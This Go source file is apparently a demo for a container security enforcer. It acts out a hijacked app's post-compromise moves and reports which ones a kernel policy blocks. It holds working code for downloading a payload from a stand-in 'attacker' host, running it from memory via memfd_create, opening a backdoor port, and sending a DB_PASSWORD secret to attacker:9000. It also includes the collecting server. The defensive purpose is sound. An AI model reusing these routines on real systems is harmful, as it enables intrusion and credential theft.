// The attack demo: a program that behaves like an app whose process an attacker has taken over.
// It contains no exploit and opens no way in. It makes the moves that usually follow a break-in
// from inside its own process and prints how each one ended. The kernel sees the same system
// calls whoever makes them, so the result is what a real intruder would get.
//
//	app            the hijacked app: runs the moves
//	app attacker   the attacker's server: hands out the "malware" and collects what is stolen
//	app malware    the harmless "malware": says that it runs
package main

import (
	"bytes"
	"errors"
	"fmt"
	"io"
	"log"
	"net"
	"net/http"
	"os"
	"os/exec"
	"runtime"
	"strings"
	"syscall"
	"time"
	"unsafe"
)

const (
	red, green, yellow, bold, reset = "\x1b[1;31m", "\x1b[1;32m", "\x1b[1;33m", "\x1b[1m", "\x1b[0m"

	attacker = "attacker"
	hidden   = "/etc/updater"
)

func main() {
	if len(os.Args) > 1 {
		switch os.Args[1] {
		case "attacker":
			serve()
		case "malware":
			fmt.Printf("malware running as uid %d", os.Getuid())
		}
		return
	}

	say("%sThe app is running. An attacker takes over its process ...%s\n\n", bold, reset)
	time.Sleep(5 * time.Second) // a policy is in force shortly after the container starts

	malware, _ := os.ReadFile("/proc/self/exe") // carried along in case the download fails
	moves := []struct {
		name string
		run  func() (string, error)
	}{
		{"Open a shell", func() (string, error) { return run("/bin/sh", "-c", "id") }},
		{"Download malware", func() (string, error) {
			b, err := download()
			if err == nil {
				malware = b
			}
			return fmt.Sprintf("%.1f MB from the attacker", float64(len(b))/1e6), err
		}},
		{"Install it on disk", func() (string, error) {
			return hidden, os.WriteFile(hidden, malware, 0o755)
		}},
		{"Run it from memory", func() (string, error) { return runFromMemory(malware) }},
		{"Open a backdoor port", func() (string, error) {
			l, err := net.Listen("tcp", ":4444")
			if err == nil {
				l.Close()
			}
			return "listening on port 4444", err
		}},
		{"Steal the DB password", func() (string, error) {
			c, err := net.DialTimeout("tcp", attacker+":9000", 3*time.Second)
			if err != nil {
				return "", err
			}
			defer c.Close()
			_, err = fmt.Fprintf(c, "DB_PASSWORD=%s\n", os.Getenv("DB_PASSWORD"))
			return "sent to the attacker", err
		}},
	}

	stopped := 0
	for i, m := range moves {
		say("  %d. %-23s", i+1, m.name)
		time.Sleep(700 * time.Millisecond)
		out, err := m.run()
		switch why, blocked := reason(err); {
		case err == nil:
			say("%sSUCCEEDED%s  %s\n", red, reset, out)
		case blocked:
			stopped++
			say("%sBLOCKED%s    %s\n", green, reset, why)
		default: // neither: the demo itself has a problem, such as an attacker that is not running
			say("%sFAILED%s     %v\n", yellow, reset, err)
		}
		time.Sleep(300 * time.Millisecond)
	}

	color := red
	if stopped == len(moves) {
		color = green
	}
	say("\n%s%d of %d moves blocked%s\n", color, stopped, len(moves), reset)
	if os.Getenv("EXPECT_BLOCKED") != "" && stopped < len(moves) {
		say("\nIs blocking on? It needs ENFORCE=container and a Linux kernel 5.15+ with BTF and cgroup v2.\n" +
			"See: docker compose logs enforcer\n")
		os.Exit(1)
	}
}

// reason says who stopped a move, if anyone did.
func reason(err error) (string, bool) {
	switch {
	case errors.Is(err, syscall.EPERM):
		return "not in policy.yaml, refused by the kernel", true
	case errors.Is(err, syscall.ENOENT):
		return "not in the image", true
	case errors.Is(err, syscall.EROFS):
		return "read-only file system", true
	}
	return "", false
}

func run(path string, args ...string) (string, error) {
	out, err := exec.Command(path, args...).Output()
	s, _, _ := strings.Cut(strings.TrimSpace(string(out)), " gid=")
	return s, err
}

func download() ([]byte, error) {
	c := http.Client{Timeout: 5 * time.Second}
	r, err := c.Get("http://" + attacker + ":8000/malware")
	if err != nil {
		return nil, err
	}
	defer r.Body.Close()
	return io.ReadAll(r.Body)
}

// runFromMemory starts a program that is in no file (memfd_create).
func runFromMemory(program []byte) (string, error) {
	nr := map[string]uintptr{"amd64": 319, "arm64": 279}[runtime.GOARCH]
	name := append([]byte("malware"), 0)
	fd, _, errno := syscall.Syscall(nr, uintptr(unsafe.Pointer(&name[0])), 1 /* MFD_CLOEXEC */, 0)
	if errno != 0 {
		return "", errno
	}
	f := os.NewFile(fd, "malware")
	defer f.Close()
	if _, err := io.Copy(f, bytes.NewReader(program)); err != nil {
		return "", err
	}
	return run(fmt.Sprintf("/proc/self/fd/%d", fd), "malware")
}

func serve() {
	self, err := os.ReadFile("/proc/self/exe")
	if err != nil {
		log.Fatal(err)
	}
	log.SetFlags(0)
	go func() {
		l, err := net.Listen("tcp", ":9000")
		if err != nil {
			log.Fatal(err)
		}
		for {
			c, err := l.Accept()
			if err != nil {
				continue
			}
			c.SetDeadline(time.Now().Add(5 * time.Second))
			if b, _ := io.ReadAll(io.LimitReader(c, 200)); len(b) > 0 {
				log.Printf("stolen: %q", strings.TrimSpace(string(b)))
			}
			c.Close()
		}
	}()
	http.HandleFunc("/malware", func(w http.ResponseWriter, _ *http.Request) { w.Write(self) })
	log.Fatal(http.ListenAndServe(":8000", nil))
}

var tty = func() bool {
	s, err := os.Stdout.Stat()
	return err == nil && s.Mode()&os.ModeCharDevice != 0
}()

// say prints, without colors when the output is not a terminal.
func say(format string, a ...any) {
	s := fmt.Sprintf(format, a...)
	if !tty {
		for _, c := range []string{red, green, yellow, bold, reset} {
			s = strings.ReplaceAll(s, c, "")
		}
	}
	fmt.Print(s)
}
